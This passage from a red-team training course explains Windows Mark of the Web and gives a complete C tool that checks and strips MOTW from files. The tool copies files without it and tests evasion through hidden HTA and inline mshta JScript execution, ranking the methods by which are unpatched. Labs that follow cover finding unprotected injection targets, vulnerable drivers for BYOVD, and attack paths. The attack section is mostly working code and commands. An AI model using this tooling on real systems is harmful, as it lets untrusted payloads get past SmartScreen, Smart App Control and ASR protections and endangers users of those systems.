## Day 1: Offensive Reconnaissance & Mitigation Fingerprinting (continued, part 2 of 2)

### Mark of the Web (MOTW)

Mark of the Web (MOTW) is a critical security boundary that determines whether downloaded files are trusted. It's implemented via NTFS Alternate Data Streams (ADS) and affects SmartScreen, Smart App Control, ASR rules, and WDAC policies.

**Why MOTW Matters for Red Teams:**

- **Initial access blocker**: Phishing attachments, downloaded payloads, and USB drops get MOTW tags
- **Execution prevention**: MOTW files trigger SmartScreen warnings, ASR blocks, and SAC enforcement
- **Defense evasion requirement**: Must bypass or remove MOTW to execute untrusted code
- **Forensics indicator**: MOTW presence/absence reveals attack vector and sophistication

**MOTW Architecture:**

```text
┌─────────────────────────────────────────────────────────────────┐
│                    Mark of the Web Flow                         │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  1. File Download/Creation                                      │
│     ┌───────────────────────────────────────────────────────┐   │
│     │ Browser/Email/SMB -> Downloads file.exe               │   │
│     │ Writes Zone.Identifier ADS to file.exe:Zone.Identifier│   │
│     │ (Windows 11 24H2+: Also writes :SmartScreen ADS)      │   │
│     └───────────────────────────────────────────────────────┘   │
│                          ↓                                      │
│  2. Zone.Identifier Content                                     │
│     ┌──────────────────────────────────────────────────────┐    │
│     │ [ZoneTransfer]                                       │    │
│     │ ZoneId=3          ← Internet zone (untrusted)        │    │
│     │ ReferrerUrl=https://attacker.example/payload.exe         │    │
│     │ HostUrl=https://attacker.example/payload.exe             │    │
│     └──────────────────────────────────────────────────────┘    │
│                          ↓                                      │
│  3. Execution Attempt                                           │
│     ┌──────────────────────────────────────────────────────┐    │
│     │ User double-clicks file.exe                          │    │
│     │ Windows checks for Zone.Identifier ADS               │    │
│     └──────────────────────────────────────────────────────┘    │
│                          ↓                                      │
│  4. Security Policy Enforcement                                 │
│     ┌──────────────────────────────────────────────────────┐    │
│     │ SmartScreen: "This file is not commonly downloaded"  │    │
│     │ Smart App Control: Block unsigned MOTW files         │    │
│     │ ASR: Block executable content from email/webmail     │    │
│     │ WDAC: Apply stricter rules to MOTW files             │    │
│     └──────────────────────────────────────────────────────┘    │
│                                                                 │
│  Zone IDs:                                                      │
│  0 = Local Computer (trusted)                                   │
│  1 = Local Intranet (trusted)                                   │
│  2 = Trusted Sites                                              │
│  3 = Internet (MOTW applied)                                    │
│  4 = Restricted Sites                                           │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

**MOTW Analysis:**

```c
// motw_recon.c
// Compile: cl src\motw_recon.c /Fe:bin\motw_recon.exe advapi32.lib shell32.lib urlmon.lib

#include <windows.h>
#include <stdio.h>
#include <shlobj.h>
#include <urlmon.h>

#pragma comment(lib, "urlmon.lib")

#define URLZONE_LOCAL_MACHINE  0
#define URLZONE_INTRANET       1
#define URLZONE_TRUSTED        2
#define URLZONE_INTERNET       3
#define URLZONE_UNTRUSTED      4

typedef struct {
    char filepath[MAX_PATH];
    BOOL hasMotw;
    DWORD zoneId;
    char referrerUrl[512];
    char hostUrl[512];
} MOTWInfo;

// Check if file has MOTW
BOOL CheckMOTW(const char* filepath, MOTWInfo* info) {
    char adsPath[MAX_PATH + 30];
    snprintf(adsPath, sizeof(adsPath), "%s:Zone.Identifier", filepath);

    HANDLE hFile = CreateFileA(adsPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        info->hasMotw = FALSE;
        return FALSE;
    }

    char buffer[2048] = {0};
    DWORD bytesRead = 0;
    ReadFile(hFile, buffer, sizeof(buffer) - 1, &bytesRead, NULL);
    CloseHandle(hFile);

    info->hasMotw = TRUE;

    char* zoneIdStr = strstr(buffer, "ZoneId=");
    if (zoneIdStr) {
        info->zoneId = atoi(zoneIdStr + 7);
    }

    char* referrerStr = strstr(buffer, "ReferrerUrl=");
    if (referrerStr) {
        char* end = strchr(referrerStr, '\r');
        if (!end) end = strchr(referrerStr, '\n');
        if (end) {
            size_t len = end - (referrerStr + 12);
            if (len < sizeof(info->referrerUrl)) {
                memcpy(info->referrerUrl, referrerStr + 12, len);
                info->referrerUrl[len] = '\0';
            }
        }
    }

    return TRUE;
}

// Remove MOTW
BOOL RemoveMOTW(const char* filepath) {
    char adsPath[MAX_PATH + 30];
    BOOL success = FALSE;

    snprintf(adsPath, sizeof(adsPath), "%s:Zone.Identifier", filepath);
    if (DeleteFileA(adsPath)) {
        printf("[+] MOTW removed\n");
        success = TRUE;
    }

    snprintf(adsPath, sizeof(adsPath), "%s:SmartScreen", filepath);
    DeleteFileA(adsPath);  // Windows 11 24H2+

    return success;
}

// Copy file without MOTW
BOOL CopyWithoutMOTW(const char* source, const char* dest) {
    HANDLE hSource = CreateFileA(source, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hSource == INVALID_HANDLE_VALUE) return FALSE;

    DWORD fileSize = GetFileSize(hSource, NULL);
    BYTE* buffer = (BYTE*)malloc(fileSize);
    DWORD bytesRead;
    ReadFile(hSource, buffer, fileSize, &bytesRead, NULL);
    CloseHandle(hSource);

    HANDLE hDest = CreateFileA(dest, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hDest == INVALID_HANDLE_VALUE) {
        free(buffer);
        return FALSE;
    }

    DWORD bytesWritten;
    WriteFile(hDest, buffer, bytesRead, &bytesWritten, NULL);
    CloseHandle(hDest);
    free(buffer);

    printf("[+] Copied without MOTW: %s -> %s\n", source, dest);
    return TRUE;
}

// Test FileFix bypass - HTA execution without MOTW
BOOL TestFileFixBypass(const char* testFile) {
    printf("\n[TEST] FileFix (HTA) Bypass\n");

    char htaPath[MAX_PATH];
    GetTempPathA(MAX_PATH, htaPath);
    strcat(htaPath, "test_filefix.hta");

    char absTestFile[MAX_PATH];
    if (!GetFullPathNameA(testFile, MAX_PATH, absTestFile, NULL)) return FALSE;

    HANDLE hFile = CreateFileA(htaPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create HTA\n");
        return FALSE;
    }

    char htaContent[4096];
    snprintf(htaContent, sizeof(htaContent),
        "<html><head><HTA:APPLICATION SHOWINTASKBAR=\"no\" WINDOWSTATE=\"minimize\"/></head>\n"
        "<body><script language=\"JScript\">\n"
        "var shell = new ActiveXObject('WScript.Shell');\n"
        "var fso = new ActiveXObject('Scripting.FileSystemObject');\n"
        "var dst = shell.ExpandEnvironmentStrings('%%TEMP%%') + '\\\\test_clean.exe';\n"
        "try { fso.CopyFile('%s', dst, true); } catch(e) {}\n"
        "window.close();\n"
        "</script></body></html>\n",
        absTestFile);

    DWORD written;
    WriteFile(hFile, htaContent, strlen(htaContent), &written, NULL);
    CloseHandle(hFile);

    char mshtaPath[MAX_PATH];
    ExpandEnvironmentStringsA("%SystemRoot%\\System32\\mshta.exe", mshtaPath, MAX_PATH);

    if (GetFileAttributesA(mshtaPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[-] mshta.exe not found\n");
        DeleteFileA(htaPath);
        return FALSE;
    }

    char execCmd[1024];
    snprintf(execCmd, sizeof(execCmd), "\"%s\" \"%s\"", mshtaPath, htaPath);

    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    BOOL success = FALSE;
    if (CreateProcessA(NULL, execCmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 5000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

        char copiedFile[MAX_PATH];
        ExpandEnvironmentStringsA("%TEMP%\\test_clean.exe", copiedFile, MAX_PATH);

        MOTWInfo info = {0};
        if (!CheckMOTW(copiedFile, &info)) {
            printf("[+] SUCCESS: File copied without MOTW via HTA\n");
            success = TRUE;
        }
        DeleteFileA(copiedFile);
    }

    DeleteFileA(htaPath);
    return success;
}

// Test mshta.exe inline execution
BOOL TestMshtaBypass(const char* testFile) {
    printf("\n[TEST] mshta.exe Inline Execution\n");

    char mshtaPath[MAX_PATH];
    ExpandEnvironmentStringsA("%SystemRoot%\\System32\\mshta.exe", mshtaPath, MAX_PATH);

    if (GetFileAttributesA(mshtaPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[-] mshta.exe not found\n");
        return FALSE;
    }

    char absTestFile[MAX_PATH];
    if (!GetFullPathNameA(testFile, MAX_PATH, absTestFile, NULL)) return FALSE;

    char inlineCmd[2048];
    snprintf(inlineCmd, sizeof(inlineCmd),
        "\"%s\" \"javascript:var s=new ActiveXObject('WScript.Shell');"
        "var f=new ActiveXObject('Scripting.FileSystemObject');"
        "var t=s.ExpandEnvironmentStrings('%%TEMP%%')+'\\\\\\\\mshta_test.exe';"
        "try{f.CopyFile('%s',t,true);}catch(e){}"
        "close();\"",
        mshtaPath, absTestFile);

    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    BOOL success = FALSE;
    if (CreateProcessA(NULL, inlineCmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 5000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

        char copiedFile[MAX_PATH];
        ExpandEnvironmentStringsA("%TEMP%\\mshta_test.exe", copiedFile, MAX_PATH);

        MOTWInfo info = {0};
        if (!CheckMOTW(copiedFile, &info)) {
            printf("[+] SUCCESS: mshta.exe executed inline code\n");
            success = TRUE;
        }
        DeleteFileA(copiedFile);
    }

    return success;
}

// Test ADS deletion
BOOL TestADSDeletion(const char* testFile) {
    printf("\n[TEST] ADS Deletion\n");

    char tempFile[MAX_PATH];
    GetTempPathA(MAX_PATH, tempFile);
    strcat(tempFile, "test_ads.exe");

    if (!CopyFileA(testFile, tempFile, FALSE)) {
        printf("[-] Failed to copy test file\n");
        return FALSE;
    }

    char adsPath[MAX_PATH + 30];
    snprintf(adsPath, sizeof(adsPath), "%s:Zone.Identifier", tempFile);
    HANDLE hAds = CreateFileA(adsPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    if (hAds == INVALID_HANDLE_VALUE) {
        DeleteFileA(tempFile);
        return FALSE;
    }

    const char* motw = "[ZoneTransfer]\r\nZoneId=3\r\n";
    DWORD written;
    WriteFile(hAds, motw, strlen(motw), &written, NULL);
    CloseHandle(hAds);

    MOTWInfo info = {0};
    if (!CheckMOTW(tempFile, &info)) {
        DeleteFileA(tempFile);
        return FALSE;
    }

    if (!DeleteFileA(adsPath)) {
        DeleteFileA(tempFile);
        return FALSE;
    }

    if (CheckMOTW(tempFile, &info)) {
        printf("[-] MOTW still present\n");
        DeleteFileA(tempFile);
        return FALSE;
    }

    printf("[+] SUCCESS: MOTW removed\n");
    DeleteFileA(tempFile);
    return TRUE;
}

// Test copy without ADS
BOOL TestCopyWithoutADS(const char* testFile) {
    printf("\n[TEST] Copy Without ADS\n");

    char sourceFile[MAX_PATH], destFile[MAX_PATH];
    GetTempPathA(MAX_PATH, sourceFile);
    strcat(sourceFile, "test_source.exe");
    GetTempPathA(MAX_PATH, destFile);
    strcat(destFile, "test_dest.exe");

    if (!CopyFileA(testFile, sourceFile, FALSE)) {
        printf("[-] Failed to copy test file\n");
        return FALSE;
    }

    char adsPath[MAX_PATH + 30];
    snprintf(adsPath, sizeof(adsPath), "%s:Zone.Identifier", sourceFile);
    HANDLE hAds = CreateFileA(adsPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    if (hAds == INVALID_HANDLE_VALUE) {
        DeleteFileA(sourceFile);
        return FALSE;
    }

    const char* motw = "[ZoneTransfer]\r\nZoneId=3\r\n";
    DWORD written;
    WriteFile(hAds, motw, strlen(motw), &written, NULL);
    CloseHandle(hAds);

    MOTWInfo info = {0};
    if (!CheckMOTW(sourceFile, &info)) {
        DeleteFileA(sourceFile);
        return FALSE;
    }

    HANDLE hSource = CreateFileA(sourceFile, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hSource == INVALID_HANDLE_VALUE) {
        DeleteFileA(sourceFile);
        return FALSE;
    }

    DWORD fileSize = GetFileSize(hSource, NULL);
    BYTE* buffer = (BYTE*)malloc(fileSize);
    DWORD bytesRead;
    ReadFile(hSource, buffer, fileSize, &bytesRead, NULL);
    CloseHandle(hSource);

    HANDLE hDest = CreateFileA(destFile, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hDest == INVALID_HANDLE_VALUE) {
        free(buffer);
        DeleteFileA(sourceFile);
        return FALSE;
    }

    DWORD bytesWritten;
    WriteFile(hDest, buffer, bytesRead, &bytesWritten, NULL);
    CloseHandle(hDest);
    free(buffer);

    if (CheckMOTW(destFile, &info)) {
        printf("[-] Destination has MOTW\n");
        DeleteFileA(sourceFile);
        DeleteFileA(destFile);
        return FALSE;
    }

    printf("[+] SUCCESS: Copied without MOTW\n");
    DeleteFileA(sourceFile);
    DeleteFileA(destFile);
    return TRUE;
}

// Run all bypass tests
void RunBypassTests(const char* testFile) {
    printf("\n=================================\n");
    printf(" MOTW Bypass Testing Suite         \n");
    printf("===================================\n");
    printf("\nTesting: %s\n", testFile);

    int total = 0, passed = 0;

    total++; if (TestFileFixBypass(testFile)) passed++;
    total++; if (TestMshtaBypass(testFile)) passed++;
    total++; if (TestADSDeletion(testFile)) passed++;
    total++; if (TestCopyWithoutADS(testFile)) passed++;

    printf("\n================================================================\n");
    printf(" Results: %d/%d bypasses working\n", passed, total);
    printf("================================================================\n");
    printf("\nRecommended methods:\n");
    printf("  1. FileFix (HTA) - UNPATCHED, most effective\n");
    printf("  2. mshta.exe inline - BY DESIGN, won't be patched\n");
    printf("  3. ADS deletion - Always works, easily detected\n");
    printf("  4. Copy without ADS - Always works, less noisy\n\n");
}

int main(int argc, char* argv[]) {
    if (argc < 2) {
        printf("\nUsage:\n");
        printf("  %s check <file>     - Check if file has MOTW\n", argv[0]);
        printf("  %s remove <file>    - Remove MOTW from file\n", argv[0]);
        printf("  %s copy <src> <dst> - Copy without MOTW\n", argv[0]);
        printf("  %s test <file>      - Test all bypass methods\n", argv[0]);
        printf("\n");
        return 1;
    }

    if (strcmp(argv[1], "check") == 0 && argc >= 3) {
        MOTWInfo info = {0};
        if (CheckMOTW(argv[2], &info)) {
            printf("\n[+] File has MOTW\n");
            printf("    ZoneId: %d ", info.zoneId);
            switch (info.zoneId) {
                case URLZONE_LOCAL_MACHINE: printf("(Local - Trusted)\n"); break;
                case URLZONE_INTRANET: printf("(Intranet - Trusted)\n"); break;
                case URLZONE_TRUSTED: printf("(Trusted Sites)\n"); break;
                case URLZONE_INTERNET: printf("(Internet - UNTRUSTED)\n"); break;
                case URLZONE_UNTRUSTED: printf("(Restricted)\n"); break;
            }
            if (info.referrerUrl[0]) printf("    Referrer: %s\n", info.referrerUrl);
        } else {
            printf("\n[-] File does NOT have MOTW\n");
        }
    }
    else if (strcmp(argv[1], "remove") == 0 && argc >= 3) {
        RemoveMOTW(argv[2]);
    }
    else if (strcmp(argv[1], "copy") == 0 && argc >= 4) {
        CopyWithoutMOTW(argv[2], argv[3]);
    }
    else if (strcmp(argv[1], "test") == 0 && argc >= 3) {
        RunBypassTests(argv[2]);
    }
    else {
        printf("[-] Unknown command\n");
        return 1;
    }

    return 0;
}
```

**Compile and Run**

```bash
cd C:\Windows_Mitigation_Lab
cl src\motw_recon.c /Fe:bin\motw_recon.exe advapi32.lib shell32.lib urlmon.lib

# Download test file via Edge (gets MOTW automatically)
# Example: https://www.7-zip.org/a/7z2408-x64.exe
# Save to: C:\Windows_Mitigation_Lab\7z2408-x64.exe

# Check if file has MOTW
.\bin\motw_recon.exe check 7z2408-x64.exe

# Test ALL bypass methods (shows what works on your system)
.\bin\motw_recon.exe test 7z2408-x64.exe

# Copy file without MOTW (less noisy than removal)
.\bin\motw_recon.exe copy 7z2408-x64.exe 7z2408-x64_clean.exe

# Remove MOTW (more noisy, detected by EDR)
.\bin\motw_recon.exe remove 7z2408-x64.exe

# PowerShell verification commands
Get-Item 7z2408-x64.exe -Stream * | Format-Table Stream, Length
Get-Content 7z2408-x64.exe -Stream Zone.Identifier -ErrorAction SilentlyContinue
Get-Content 7z2408-x64.exe -Stream SmartScreen -ErrorAction SilentlyContinue  # Windows 11 24H2+
Get-Item 7z2408-x64.exe | Select-Object Name, Length, LastWriteTime
```

### Practical Exercise

**Lab 1.1: System Reconnaissance (Windows)**

1. Run `unified_recon.exe` on your target Windows VM
2. Document which system-level mitigations are enabled (VBS, CET, XFG)
3. Identify the attack surface based on findings

**Lab 1.2: Process Hunting (Windows)**

1. Identify processes running without CFG/XFG
2. Check for CET Shadow Stack status on high-value targets (lsass.exe)
3. Document potential injection targets without modern mitigations

**Lab 1.3: Driver Enumeration (Windows)**

1. List all loaded kernel drivers
2. Cross-reference with loldrivers.io
3. Identify potential BYOVD targets

**Lab 1.4: Linux Reconnaissance**

1. Run `linux_mitigation_scanner.sh` on target Linux system
2. Check io_uring status (critical for seccomp bypass!)
3. Document Landlock, eBPF LSM, and user namespace status
4. Identify attack paths based on what's enabled/disabled

**Lab 1.5: Attack Path Planning**
Based on your recon, document:

- Primary attack vector (kernel/usermode)
- Required primitives (info leak, code exec, privesc)
- Mitigation bypass requirements

### Key Takeaways

- **Recon is critical**: Know your target's defenses before attacking
- **Weak processes exist**: Even modern systems have legacy unprotected binaries
- **VBS status determines kernel attack viability**
- **Driver enumeration reveals BYOVD opportunities**
- **Attack path planning saves time and reduces detection risk**

### Discussion Questions

1. How would you prioritize targets based on recon findings?
2. What additional information would you gather before exploitation?
3. How does Windows 24H2 KASLR restriction affect kernel exploitation?
4. Why is knowing VBS/HVCI status critical for your attack plan?
5. How would you approach a fully hardened system (all mitigations enabled)?

